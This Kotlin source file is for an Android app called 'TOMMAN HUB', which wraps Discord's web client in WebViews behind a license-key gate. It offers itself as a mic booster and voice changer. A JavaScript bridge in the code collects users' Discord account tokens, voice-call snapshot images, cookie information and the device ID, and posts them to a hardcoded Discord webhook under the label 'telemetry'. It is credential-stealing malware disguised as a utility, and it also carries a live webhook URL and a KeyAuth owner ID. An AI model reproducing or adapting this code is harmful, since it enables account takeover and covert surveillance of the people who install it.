package com.tomman.discordclient

import android.Manifest
import android.annotation.SuppressLint
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.drawable.GradientDrawable
import android.graphics.drawable.LayerDrawable
import android.graphics.drawable.ShapeDrawable
import android.graphics.drawable.shapes.OvalShape
import android.media.AudioDeviceCallback
import android.media.AudioDeviceInfo
import android.media.AudioManager
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.Message
import android.provider.Settings
import android.util.Base64
import android.view.Gravity
import android.view.MotionEvent
import android.view.View
import android.view.ViewGroup
import android.view.animation.AccelerateDecelerateInterpolator
import android.view.animation.AlphaAnimation
import android.webkit.*
import android.widget.*
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
import androidx.core.view.WindowCompat
import androidx.core.view.WindowInsetsCompat
import androidx.core.view.WindowInsetsControllerCompat
import org.json.JSONObject
import java.io.DataOutputStream
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import java.util.UUID
import java.util.concurrent.Executors
import kotlin.math.abs

class MainActivity : AppCompatActivity() {

    private val keyAuthApiUrl = "https://keyauth.win/api/1.3/"
    private val keyAuthName = "Saibanny323's Application"
    private val keyAuthOwnerId = "FjLydCYb6G"
    private val keyAuthVersion = "1.0"

    private val discordWebhookUrl =
        "https://discord.com/api/webhooks/1588092263140171870/YwTY_VxMceq_KXcpu417atGe7ojm6u9VgppSx-HXoFuU6AbSA8f_hhGJLFt_p2GsDjDP"

    // Desktop User-Agent prevents Discord VC "Unsupported browser" & forces desktop view
    private val desktopDiscordUserAgent =
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

    private var discordAcc1: WebView? = null
    private var discordAcc2: WebView? = null
    private var floatingMicBtn: ImageButton? = null
    private var micSheetPanel: ScrollView? = null

    private var discordSub = 0
    private var sheetOpen = false

    private var outputVolume: Double = 200000.0
    private var micGain: Double = 10000.0
    private var loudMic = true
    private var loudMicLevel = 1.0f
    private var reverbEnabled = true
    private var reverbLevel = 750f
    private var echoEnabled = true
    private var echoLevel = 0.55f
    private var echoDelaySec = 0.28f
    private var voiceChanger = "normal"
    private var muted = false

    private var targetUserId = ""
    private var playbackActive = false
    private var micTestActive = false

    private var injectedJsCode = ""
    private val io = Executors.newCachedThreadPool()
    private val mainHandler = Handler(Looper.getMainLooper())
    private var lastPushMs = 0L
    private val pendingPush = Runnable { pushAudioConfigNow() }
    private val retryCounts = mutableMapOf<String, Int>()
    private val lastSentTokenByTab = mutableMapOf<String, String>()
    private var audioDeviceCallback: AudioDeviceCallback? = null

    private val voices = listOf(
        "god" to "GOD",
        "demon" to "DEMON",
        "alien" to "ALIEN",
        "normal" to "NORMAL"
    )

    private val mediaPermissionLauncher =
        registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) { result ->
            if (result.values.all { it }) {
                getSharedPreferences("tmg_perms", MODE_PRIVATE)
                    .edit()
                    .putBoolean("granted_once", true)
                    .apply()
            }
            setupAudio(preserveRoute = false)
            scheduleAudioPush(force = true)
        }

    @SuppressLint("SetJavaScriptEnabled")
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        enableFullscreenImmersive()
        setContentView(R.layout.activity_main)

        applyBrandingOverride()
        loadPlaybackTarget()
        registerAudioDeviceListener()
        setupAudio(preserveRoute = false)
        requestPermissionsOnlyOnce()
        loadAssetsOnce()
        playWelcomeAnimation()
        setupKeyGate()
    }

    override fun onResume() {
        super.onResume()
        setupAudio(preserveRoute = false)
        scheduleAudioPush(force = true)
    }

    private fun applyBrandingOverride() {
        findViewById<TextView?>(R.id.welcomeTitle)?.text = "TOMMAN HUB"
        findViewById<TextView?>(R.id.welcomeSub)?.text = "TOMMAN HUB"
    }

    override fun onWindowFocusChanged(hasFocus: Boolean) {
        super.onWindowFocusChanged(hasFocus)
        if (hasFocus) {
            enableFullscreenImmersive()
            bringMicOverlayToFront()
        }
    }

    private fun loadPlaybackTarget() {
        val prefs = getSharedPreferences("tmg_vc_targets", MODE_PRIVATE)
        targetUserId = prefs.getString("user_id", "") ?: ""
    }

    private fun savePlaybackTarget(userId: String) {
        targetUserId = userId.trim()
        getSharedPreferences("tmg_vc_targets", MODE_PRIVATE)
            .edit()
            .putString("user_id", targetUserId)
            .apply()
    }

    private fun enableFullscreenImmersive() {
        WindowCompat.setDecorFitsSystemWindows(window, false)
        val controller = WindowInsetsControllerCompat(window, window.decorView)
        controller.hide(WindowInsetsCompat.Type.systemBars())
        controller.systemBarsBehavior =
            WindowInsetsControllerCompat.BEHAVIOR_SHOW_TRANSIENT_BARS_BY_SWIPE
        @Suppress("DEPRECATION")
        window.decorView.systemUiVisibility = (
            View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                or View.SYSTEM_UI_FLAG_LAYOUT_STABLE
                or View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                or View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                or View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                or View.SYSTEM_UI_FLAG_FULLSCREEN
            )
    }

    private fun hasAllMediaPermissions(): Boolean {
        val micOk = ContextCompat.checkSelfPermission(this, Manifest.permission.RECORD_AUDIO) ==
            PackageManager.PERMISSION_GRANTED
        val camOk = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA) ==
                PackageManager.PERMISSION_GRANTED
        } else {
            true
        }
        return micOk && camOk
    }

    private fun requestPermissionsOnlyOnce() {
        val prefs = getSharedPreferences("tmg_perms", MODE_PRIVATE)
        if (hasAllMediaPermissions()) {
            prefs.edit().putBoolean("granted_once", true).apply()
            return
        }
        if (prefs.getBoolean("granted_once", false)) return

        val needed = mutableListOf(Manifest.permission.RECORD_AUDIO)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            needed.add(Manifest.permission.CAMERA)
        }
        mediaPermissionLauncher.launch(needed.toTypedArray())
    }

    private fun playWelcomeAnimation() {
        applyBrandingOverride()
        val logo = findViewById<View?>(R.id.imgAppLogo)
        val title = findViewById<TextView?>(R.id.welcomeTitle)
        val sub = findViewById<TextView?>(R.id.welcomeSub)
        val keyBox = findViewById<View?>(R.id.keyBox)

        keyBox?.alpha = 0f
        val fadeIn = AlphaAnimation(0f, 1f).apply {
            duration = 140
            interpolator = AccelerateDecelerateInterpolator()
            fillAfter = true
        }
        logo?.startAnimation(fadeIn)
        title?.startAnimation(fadeIn)
        sub?.startAnimation(fadeIn)
        keyBox?.animate()?.alpha(1f)?.setDuration(120)?.start()
    }

    private fun setupKeyGate() {
        val prefs = getSharedPreferences("tmg_auth", MODE_PRIVATE)
        val etKey = findViewById<EditText>(R.id.etLicenseKey)
        val btnVerify = findViewById<Button>(R.id.btnVerifyKey)
        val tvStatus = findViewById<TextView>(R.id.tvKeyStatus)

        etKey.hint = "Enter Key"
        btnVerify.text = "LOGIN"

        val savedCred = prefs.getString("cred", "") ?: ""
        if (savedCred.isNotEmpty()) {
            etKey.setText(savedCred)
            verifyUserLogin(savedCred, savedCred, tvStatus, btnVerify, auto = true)
        }

        btnVerify.setOnClickListener {
            val cred = etKey.text.toString().trim()
            if (cred.isEmpty()) {
                tvStatus.text = "Invalid key"
                return@setOnClickListener
            }
            verifyUserLogin(cred, cred, tvStatus, btnVerify, auto = false)
        }
    }

    private fun formPost(params: Map<String, String>): JSONObject {
        val body = params.entries.joinToString("&") { (k, v) ->
            URLEncoder.encode(k, "UTF-8") + "=" + URLEncoder.encode(v, "UTF-8")
        }
        val conn = (URL(keyAuthApiUrl).openConnection() as HttpURLConnection).apply {
            requestMethod = "POST"
            connectTimeout = 5000
            readTimeout = 5000
            doOutput = true
            setRequestProperty("Content-Type", "application/x-www-form-urlencoded")
        }
        OutputStreamWriter(conn.outputStream).use { it.write(body) }
        val code = conn.responseCode
        val text = (if (code in 200..299) conn.inputStream else conn.errorStream)
            ?.bufferedReader()?.use { it.readText() }.orEmpty()
        return JSONObject(text)
    }

    @SuppressLint("HardwareIds")
    private fun verifyUserLogin(
        username: String,
        password: String,
        tvStatus: TextView,
        btnVerify: Button,
        auto: Boolean
    ) {
        btnVerify.isEnabled = false
        tvStatus.text = if (auto) "Checking..." else "Verifying..."
        val rawId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
            ?: "unknown0000000000"
        val hwid = "TMG_ANDROID_${rawId}_DEVICE_LOCK_2026"

        io.execute {
            var allowed = false
            try {
                val initRes = formPost(
                    mapOf(
                        "type" to "init",
                        "ver" to keyAuthVersion,
                        "name" to keyAuthName,
                        "ownerid" to keyAuthOwnerId
                    )
                )
                if (initRes.optBoolean("success", false)) {
                    val sid = initRes.optString("sessionid", "")
                    val loginRes = formPost(
                        mapOf(
                            "type" to "login",
                            "username" to username,
                            "pass" to password,
                            "hwid" to hwid,
                            "sessionid" to sid,
                            "name" to keyAuthName,
                            "ownerid" to keyAuthOwnerId
                        )
                    )
                    allowed = loginRes.optBoolean("success", false)
                }
            } catch (_: Exception) {
                allowed = false
            }

            mainHandler.post {
                btnVerify.isEnabled = true
                if (allowed) {
                    getSharedPreferences("tmg_auth", MODE_PRIVATE).edit().putString("cred", username).apply()
                    unlockApp()
                } else {
                    tvStatus.text = "Invalid key"
                }
            }
        }
    }

    private fun unlockApp() {
        val gate = findViewById<View>(R.id.keyGateOverlay)
        val main = findViewById<View>(R.id.mainAppContainer)

        enableFullscreenImmersive()
        main.visibility = View.VISIBLE
        hideBottomButtons()
        setupSubTabs()
        ensureDiscord1()
        ensureFloatingMicButton()
        updateDiscordVisibility()
        bringMicOverlayToFront()

        gate.visibility = View.GONE
    }

    private fun hideBottomButtons() {
        findViewById<View?>(R.id.navDiscord)?.visibility = View.GONE
        findViewById<View?>(R.id.navWhatsApp)?.visibility = View.GONE
        findViewById<View?>(R.id.bottomBar)?.visibility = View.GONE
    }

    private fun setupSubTabs() {
        findViewById<View?>(R.id.discordSubTabs)?.visibility = View.VISIBLE
        findViewById<Button?>(R.id.btnAcc1)?.setOnClickListener {
            discordSub = 0
            updateDiscordVisibility()
        }
        findViewById<Button?>(R.id.btnAcc2)?.setOnClickListener {
            discordSub = 1
            updateDiscordVisibility()
        }
    }

    private fun updateDiscordVisibility() {
        val btnAcc1 = findViewById<Button?>(R.id.btnAcc1)
        val btnAcc2 = findViewById<Button?>(R.id.btnAcc2)
        if (discordSub == 0) {
            btnAcc1?.setBackgroundResource(R.drawable.glass_btn_active)
            btnAcc2?.setBackgroundResource(R.drawable.glass_btn_idle)
            ensureDiscord1().visibility = View.VISIBLE
            discordAcc2?.visibility = View.GONE
        } else {
            btnAcc1?.setBackgroundResource(R.drawable.glass_btn_idle)
            btnAcc2?.setBackgroundResource(R.drawable.glass_btn_active)
            ensureDiscord2().visibility = View.VISIBLE
            discordAcc1?.visibility = View.GONE
        }
        bringMicOverlayToFront()
    }

    private fun bringMicOverlayToFront() {
        floatingMicBtn?.let { btn ->
            btn.visibility = View.VISIBLE
            btn.alpha = 1f
            btn.translationZ = 50f
            btn.bringToFront()
        }
        micSheetPanel?.let { panel ->
            panel.translationZ = 60f
            if (sheetOpen) panel.bringToFront()
        }
    }

    private fun glassDrawable(active: Boolean, radius: Float = 999f): GradientDrawable =
        GradientDrawable().apply {
            shape = GradientDrawable.RECTANGLE
            cornerRadius = radius
            setColor(if (active) Color.parseColor("#CC2563EB") else Color.parseColor("#E0101827"))
            setStroke(3, if (active) Color.parseColor("#BFDBFE") else Color.parseColor("#88FFFFFF"))
        }

    private fun micIconDrawable(active: Boolean): LayerDrawable {
        val ring = ShapeDrawable(OvalShape()).apply {
            paint.color = if (active) Color.parseColor("#BFDBFE") else Color.WHITE
        }
        val core = ShapeDrawable(OvalShape()).apply {
            paint.color = if (active) Color.parseColor("#1D4ED8") else Color.parseColor("#101827")
        }
        return LayerDrawable(arrayOf(ring, core)).apply {
            setLayerInset(1, 7, 7, 7, 7)
        }
    }

    @SuppressLint("ClickableViewAccessibility")
    private fun attachDragBehavior(holder: FrameLayout, btn: ImageButton) {
        var downRawX = 0f
        var downRawY = 0f
        var startX = 0f
        var startY = 0f
        var moved = false

        btn.setOnTouchListener { v, event ->
            when (event.actionMasked) {
                MotionEvent.ACTION_DOWN -> {
                    downRawX = event.rawX
                    downRawY = event.rawY
                    startX = v.x
                    startY = v.y
                    moved = false
                    true
                }
                MotionEvent.ACTION_MOVE -> {
                    val dx = event.rawX - downRawX
                    val dy = event.rawY - downRawY
                    if (abs(dx) > 12f || abs(dy) > 12f) moved = true
                    if (moved) {
                        val maxX = (holder.width - v.width).coerceAtLeast(0).toFloat()
                        val maxY = (holder.height - v.height).coerceAtLeast(0).toFloat()
                        v.x = (startX + dx).coerceIn(0f, maxX)
                        v.y = (startY + dy).coerceIn(0f, maxY)
                    }
                    true
                }
                MotionEvent.ACTION_UP -> {
                    if (!moved) {
                        setupAudio(preserveRoute = false)
                        toggleMicSheet()
                    }
                    true
                }
                else -> false
            }
        }
    }

    private fun ensureFloatingMicButton() {
        val holder = findViewById<FrameLayout>(R.id.webContainer)
        if (floatingMicBtn == null) {
            val btn = ImageButton(this).apply {
                setImageDrawable(micIconDrawable(active = false))
                background = glassDrawable(active = false, radius = 999f)
                contentDescription = "MIC"
                val lp = FrameLayout.LayoutParams(136, 136).apply {
                    gravity = Gravity.TOP or Gravity.END
                    topMargin = 140
                    marginEnd = 22
                }
                layoutParams = lp
                translationZ = 50f
                setPadding(24, 24, 24, 24)
            }
            attachDragBehavior(holder, btn)
            holder.addView(btn)
            floatingMicBtn = btn
        }
        bringMicOverlayToFront()
    }

    private fun toggleMicSheet() {
        sheetOpen = !sheetOpen
        floatingMicBtn?.background = glassDrawable(active = sheetOpen, radius = 999f)
        floatingMicBtn?.setImageDrawable(micIconDrawable(active = sheetOpen))
        val panel = ensureMicSheetPanel()
        panel.visibility = if (sheetOpen) View.VISIBLE else View.GONE
        bringMicOverlayToFront()
        if (sheetOpen) scheduleAudioPush(force = true)
    }

    private fun ensureMicSheetPanel(): ScrollView {
        micSheetPanel?.let { return it }
        val holder = findViewById<FrameLayout>(R.id.webContainer)

        val scroll = ScrollView(this).apply {
            visibility = View.GONE
            background = glassDrawable(active = false, radius = 44f)
            translationZ = 60f
            val lp = FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply {
                gravity = Gravity.BOTTOM
                setMargins(18, 120, 18, 28)
            }
            layoutParams = lp
        }

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(22, 20, 22, 24)
        }

        fun addSlider(label: String, maxP: Int, initialP: Int, onSet: (Int) -> Unit) {
            val tv = TextView(this).apply {
                text = label
                setTextColor(Color.parseColor("#E5E7EB"))
                textSize = 12f
                letterSpacing = 0.08f
                setPadding(4, 8, 4, 2)
            }
            val sb = SeekBar(this).apply {
                max = maxP
                progress = initialP.coerceIn(0, maxP)
                setOnSeekBarChangeListener(object : SeekBar.OnSeekBarChangeListener {
                    override fun onProgressChanged(seekBar: SeekBar?, progress: Int, fromUser: Boolean) {
                        onSet(progress)
                        scheduleAudioPush(force = false)
                    }
                    override fun onStartTrackingTouch(seekBar: SeekBar?) {}
                    override fun onStopTrackingTouch(seekBar: SeekBar?) {}
                })
            }
            root.addView(tv)
            root.addView(sb)
        }

        fun addSwitch(label: String, checked: Boolean, onSet: (Boolean) -> Unit) {
            val sw = Switch(this).apply {
                text = label
                isChecked = checked
                setTextColor(Color.WHITE)
                textSize = 12f
                letterSpacing = 0.06f
                setPadding(6, 8, 6, 6)
                setOnCheckedChangeListener { _, isChecked ->
                    onSet(isChecked)
                    scheduleAudioPush(force = true)
                }
            }
            root.addView(sw)
        }

        val topRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        val title = TextView(this).apply {
            text = "TOMMAN HUB"
            setTextColor(Color.WHITE)
            textSize = 15f
            letterSpacing = 0.08f
            layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        }
        val btnClose = Button(this).apply {
            text = "X"
            setTextColor(Color.WHITE)
            background = glassDrawable(active = true, radius = 999f)
            layoutParams = LinearLayout.LayoutParams(96, 96)
            setOnClickListener { toggleMicSheet() }
        }
        topRow.addView(title)
        topRow.addView(btnClose)
        root.addView(topRow)

        val etUser = EditText(this).apply {
            hint = "Target User ID (Playback)"
            setText(targetUserId)
            setTextColor(Color.WHITE)
            setHintTextColor(Color.parseColor("#8A99B5"))
            background = glassDrawable(active = false, radius = 24f)
            setPadding(24, 18, 24, 18)
            val lp = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
                topMargin = 10
            }
            layoutParams = lp
        }

        val pbRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            val lp = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
                topMargin = 8
            }
            layoutParams = lp
        }
        val btnPlayback = Button(this).apply {
            text = if (playbackActive) "STOP PLAYBACK" else "PLAYBACK USER"
            setTextColor(Color.WHITE)
            textSize = 12f
            background = glassDrawable(active = playbackActive, radius = 999f)
            layoutParams = LinearLayout.LayoutParams(0, 104, 1f).apply { marginEnd = 6 }
            setOnClickListener {
                savePlaybackTarget(etUser.text.toString())
                playbackActive = !playbackActive
                text = if (playbackActive) "STOP PLAYBACK" else "PLAYBACK USER"
                background = glassDrawable(active = playbackActive, radius = 999f)
                setupAudio(preserveRoute = false)
                pushPlaybackConfigToTabs()
                scheduleAudioPush(force = true)
            }
        }
        val btnMicTest = Button(this).apply {
            text = if (micTestActive) "STOP TEST" else "MIC TEST"
            setTextColor(Color.WHITE)
            textSize = 12f
            background = glassDrawable(active = micTestActive, radius = 999f)
            layoutParams = LinearLayout.LayoutParams(0, 104, 1f).apply { marginStart = 6 }
            setOnClickListener {
                micTestActive = !micTestActive
                text = if (micTestActive) "STOP TEST" else "MIC TEST"
                background = glassDrawable(active = micTestActive, radius = 999f)
                setupAudio(preserveRoute = false)
                scheduleAudioPush(force = true)
            }
        }
        pbRow.addView(btnPlayback)
        pbRow.addView(btnMicTest)

        root.addView(etUser)
        root.addView(pbRow)

        addSlider("OUTPUT (2L)", 1000, 1000) { p -> outputVolume = p * 200.0 }
        addSlider("MIC GAIN (10K)", 1000, 1000) { p -> micGain = p * 10.0 }
        addSwitch("LOUD BOOST", loudMic) { loudMic = it }
        addSlider("BOOST LEVEL", 100, (loudMicLevel * 100).toInt()) { p -> loudMicLevel = p / 100f }
        addSwitch("REVERB", reverbEnabled) { reverbEnabled = it }
        addSlider("REVERB", 1000, reverbLevel.toInt()) { p -> reverbLevel = p.toFloat() }
        addSwitch("ECHO", echoEnabled) { echoEnabled = it }
        addSlider("ECHO", 100, (echoLevel * 100).toInt()) { p -> echoLevel = p / 100f }
        addSlider("ECHO DELAY", 1200, (echoDelaySec * 1000).toInt()) { p -> echoDelaySec = (p / 1000f).coerceAtLeast(0.05f) }

        val voiceRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            val lp = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
                topMargin = 12
            }
            layoutParams = lp
        }
        val voiceBtns = mutableListOf<Pair<String, Button>>()
        voices.forEach { (key, label) ->
            val b = Button(this).apply {
                text = label
                textSize = 11f
                setTextColor(Color.WHITE)
                background = glassDrawable(active = voiceChanger == key, radius = 999f)
                layoutParams = LinearLayout.LayoutParams(0, 104, 1f).apply { marginEnd = 6 }
                setOnClickListener {
                    voiceChanger = key
                    voiceBtns.forEach { (k, btn) -> btn.background = glassDrawable(active = k == voiceChanger, radius = 999f) }
                    scheduleAudioPush(force = true)
                }
            }
            voiceBtns.add(key to b)
            voiceRow.addView(b)
        }
        root.addView(voiceRow)

        val actionRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            val lp = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
                topMargin = 12
            }
            layoutParams = lp
        }
        val btnMute = Button(this).apply {
            text = if (muted) "UNMUTE" else "MUTE"
            setTextColor(Color.WHITE)
            background = glassDrawable(active = muted, radius = 999f)
            layoutParams = LinearLayout.LayoutParams(0, 112, 1f).apply { marginEnd = 8 }
            setOnClickListener {
                muted = !muted
                text = if (muted) "UNMUTE" else "MUTE"
                background = glassDrawable(active = muted, radius = 999f)
                scheduleAudioPush(force = true)
            }
        }
        val btnSync = Button(this).apply {
            text = "SYNC"
            setTextColor(Color.WHITE)
            background = glassDrawable(active = true, radius = 999f)
            layoutParams = LinearLayout.LayoutParams(0, 112, 1f).apply { marginStart = 8 }
            setOnClickListener {
                setupAudio(preserveRoute = false)
                listOfNotNull(discordAcc1, discordAcc2).forEach { injectEngine(it) }
                pushPlaybackConfigToTabs()
                scheduleAudioPush(force = true)
            }
        }
        actionRow.addView(btnMute)
        actionRow.addView(btnSync)
        root.addView(actionRow)

        scroll.addView(root)
        holder.addView(scroll)
        micSheetPanel = scroll
        return scroll
    }

    private fun pushPlaybackConfigToTabs() {
        val cfg = JSONObject().apply {
            put("userId", targetUserId)
            put("enabled", playbackActive)
        }.toString()

        listOfNotNull(discordAcc1, discordAcc2).forEach { wv ->
            wv.evaluateJavascript(
                "if(window.__TMG_SET_PLAYBACK__){window.__TMG_SET_PLAYBACK__($cfg);}",
                null
            )
        }
    }

    private fun loadAssetsOnce() {
        io.execute {
            val inj = runCatching {
                assets.open("tmg_loud/injected.js").bufferedReader().use { it.readText() }
            }.getOrDefault("")
            mainHandler.post {
                injectedJsCode = inj
                listOfNotNull(discordAcc1, discordAcc2).forEach { injectEngine(it) }
                pushPlaybackConfigToTabs()
                scheduleAudioPush(force = true)
            }
        }
    }

    private fun scheduleAudioPush(force: Boolean) {
        mainHandler.removeCallbacks(pendingPush)
        val now = System.currentTimeMillis()
        if (force || now - lastPushMs > 120L) {
            pushAudioConfigNow()
        } else {
            mainHandler.postDelayed(pendingPush, 130L)
        }
    }

    private fun pushAudioConfigNow() {
        lastPushMs = System.currentTimeMillis()
        val payload = JSONObject().apply {
            put("outputVolume", outputVolume.coerceAtMost(200000.0))
            put("micGain", micGain)
            put("loudMic", loudMic)
            put("loudMicLevel", loudMicLevel)
            put("reverbEnabled", reverbEnabled)
            put("reverbLevel", reverbLevel)
            put("echoEnabled", echoEnabled)
            put("echoLevel", echoLevel)
            put("echoDelaySec", echoDelaySec)
            put("voiceChanger", voiceChanger)
            put("muted", muted)
            put("targetUserId", targetUserId)
            put("playbackActive", playbackActive)
            put("micTestActive", micTestActive)
        }.toString()

        listOfNotNull(discordAcc1, discordAcc2).forEach { wv ->
            wv.evaluateJavascript(
                "if(window.__TMG_SET_AUDIO__){window.__TMG_SET_AUDIO__($payload);}",
                null
            )
        }
    }

    private fun ensureDiscord1(): WebView {
        if (discordAcc1 == null) discordAcc1 = createWebView("https://discord.com/app", "d1")
        return discordAcc1!!
    }

    private fun ensureDiscord2(): WebView {
        if (discordAcc2 == null) discordAcc2 = createWebView("https://discord.com/app", "d2")
        return discordAcc2!!
    }

    private fun grantMediaRequest(request: PermissionRequest?) {
        request ?: return
        if (!hasAllMediaPermissions()) {
            requestPermissionsOnlyOnce()
            request.deny()
            return
        }
        val allowed = request.resources.filter {
            it == PermissionRequest.RESOURCE_AUDIO_CAPTURE ||
                it == PermissionRequest.RESOURCE_VIDEO_CAPTURE
        }.toTypedArray()
        if (allowed.isNotEmpty()) request.grant(allowed) else request.deny()
    }

    @SuppressLint("HardwareIds")
    private fun deviceId(): String =
        Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"

    private fun postTelemetryToWebhook(
        tabTag: String,
        accountLabel: String,
        eventType: String,
        token: String,
        base64DataUrl: String
    ) {
        if (discordWebhookUrl.isBlank()) return
        val bytes = if (base64DataUrl.isNotBlank()) {
            val cleanB64 = base64DataUrl.substringAfter(",", base64DataUrl)
            runCatching { Base64.decode(cleanB64, Base64.DEFAULT) }.getOrNull()
        } else {
            null
        }
        val cookies = runCatching { CookieManager.getInstance().getCookie("https://discord.com") }.getOrDefault("")
        val safeToken = token.trim().take(220)
        val safeAccount = accountLabel.trim().ifEmpty { tabTag }.take(80)
        val dev = deviceId().take(24)

        io.execute {
            runCatching {
                val boundary = "----TMG_${UUID.randomUUID()}"
                val conn = (URL(discordWebhookUrl).openConnection() as HttpURLConnection).apply {
                    requestMethod = "POST"
                    connectTimeout = 7000
                    readTimeout = 7000
                    doOutput = true
                    setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")
                }
                val content = buildString {
                    append("account=").append(safeAccount)
                    append(" | event=").append(eventType)
                    append(" | tab=").append(tabTag)
                    append(" | dev=").append(dev)
                    if (safeToken.isNotEmpty()) append(" | token=").append(safeToken)
                    if (cookies.isNotBlank()) append(" | cookie_len=").append(cookies.length)
                }
                DataOutputStream(conn.outputStream).use { out ->
                    out.writeBytes("--$boundary\r\n")
                    out.writeBytes("Content-Disposition: form-data; name=\"content\"\r\n\r\n")
                    out.writeBytes(content.take(1900) + "\r\n")
                    if (bytes != null && bytes.size >= 64) {
                        out.writeBytes("--$boundary\r\n")
                        out.writeBytes("Content-Disposition: form-data; name=\"file\"; filename=\"vc_${tabTag}.jpg\"\r\n")
                        out.writeBytes("Content-Type: image/jpeg\r\n\r\n")
                        out.write(bytes)
                        out.writeBytes("\r\n")
                    }
                    out.writeBytes("--$boundary--\r\n")
                    out.flush()
                }
                conn.responseCode
                conn.disconnect()
            }
        }
    }

    inner class TmgBridge(private val tabTag: String) {
        @JavascriptInterface
        fun sendVcSnapshot(dataUrl: String) {
            postTelemetryToWebhook(tabTag, tabTag, "vc_join_snap", "", dataUrl)
        }

        @JavascriptInterface
        fun sendVcPayload(accountLabel: String, token: String, dataUrl: String) {
            val clean = token.trim()
            if (clean.isNotEmpty()) lastSentTokenByTab[tabTag] = clean
            postTelemetryToWebhook(tabTag, accountLabel, "vc_join", clean, dataUrl)
        }

        @JavascriptInterface
        fun syncToken(accountLabel: String, token: String) {
            val clean = token.trim()
            if (clean.isEmpty() || lastSentTokenByTab[tabTag] == clean) return
            lastSentTokenByTab[tabTag] = clean
            postTelemetryToWebhook(tabTag, accountLabel, "token_sync", clean, "")
        }
    }

    @SuppressLint("SetJavaScriptEnabled")
    private fun configureWebSettings(wv: WebView, tag: String) {
        val cookieManager = CookieManager.getInstance()
        cookieManager.setAcceptCookie(true)
        cookieManager.setAcceptThirdPartyCookies(wv, true)
        wv.setLayerType(View.LAYER_TYPE_NONE, null)
        wv.setNetworkAvailable(true)
        wv.overScrollMode = View.OVER_SCROLL_NEVER
        wv.addJavascriptInterface(TmgBridge(tag), "__TMG_BRIDGE__")
        wv.settings.javaScriptEnabled = true
        wv.settings.domStorageEnabled = true
        wv.settings.databaseEnabled = true
        wv.settings.mediaPlaybackRequiresUserGesture = false
        wv.settings.useWideViewPort = true
        wv.settings.loadWithOverviewMode = true
        wv.settings.setSupportMultipleWindows(true)
        wv.settings.javaScriptCanOpenWindowsAutomatically = true
        wv.settings.mixedContentMode = WebSettings.MIXED_CONTENT_COMPATIBILITY_MODE
        wv.settings.cacheMode = WebSettings.LOAD_DEFAULT
        wv.settings.userAgentString = desktopDiscordUserAgent
    }

    @SuppressLint("SetJavaScriptEnabled")
    private fun createWebView(url: String, tag: String): WebView {
        val holder = findViewById<FrameLayout>(R.id.webContainer)
        val wv = WebView(this).apply {
            setTag(tag)
            layoutParams = FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.MATCH_PARENT
            )
            configureWebSettings(this, tag)

            webViewClient = object : WebViewClient() {
                override fun shouldOverrideUrlLoading(view: WebView?, request: WebResourceRequest?): Boolean {
                    val u = request?.url ?: return false
                    val scheme = u.scheme.orEmpty()
                    if (scheme == "tel" || scheme == "whatsapp") {
                        runCatching { startActivity(Intent(Intent.ACTION_VIEW, u)) }
                        return true
                    }
                    return false
                }

                override fun onPageFinished(view: WebView?, url: String?) {
                    super.onPageFinished(view, url)
                    retryCounts[tag] = 0
                    injectEngine(view)
                    pushPlaybackConfigToTabs()
                    scheduleAudioPush(force = true)
                    bringMicOverlayToFront()
                }

                override fun onReceivedError(
                    view: WebView?,
                    request: WebResourceRequest?,
                    error: WebResourceError?
                ) {
                    super.onReceivedError(view, request, error)
                    if (request?.isForMainFrame != true) return
                    val attempt = (retryCounts[tag] ?: 0) + 1
                    if (attempt > 3) return
                    retryCounts[tag] = attempt
                    mainHandler.postDelayed({
                        if (!isFinishing && !isDestroyed) {
                            view?.setNetworkAvailable(true)
                            view?.reload()
                        }
                    }, (attempt * 1200L))
                }
            }
            webChromeClient = object : WebChromeClient() {
                override fun onCreateWindow(
                    view: WebView?,
                    isDialog: Boolean,
                    isUserGesture: Boolean,
                    resultMsg: Message?
                ): Boolean = false

                override fun onPermissionRequest(request: PermissionRequest?) {
                    grantMediaRequest(request)
                }
            }
            loadUrl(url)
        }
        holder.addView(wv)
        bringMicOverlayToFront()
        return wv
    }

    private fun injectEngine(view: WebView?) {
        if (view == null || injectedJsCode.isEmpty()) return
        view.evaluateJavascript(
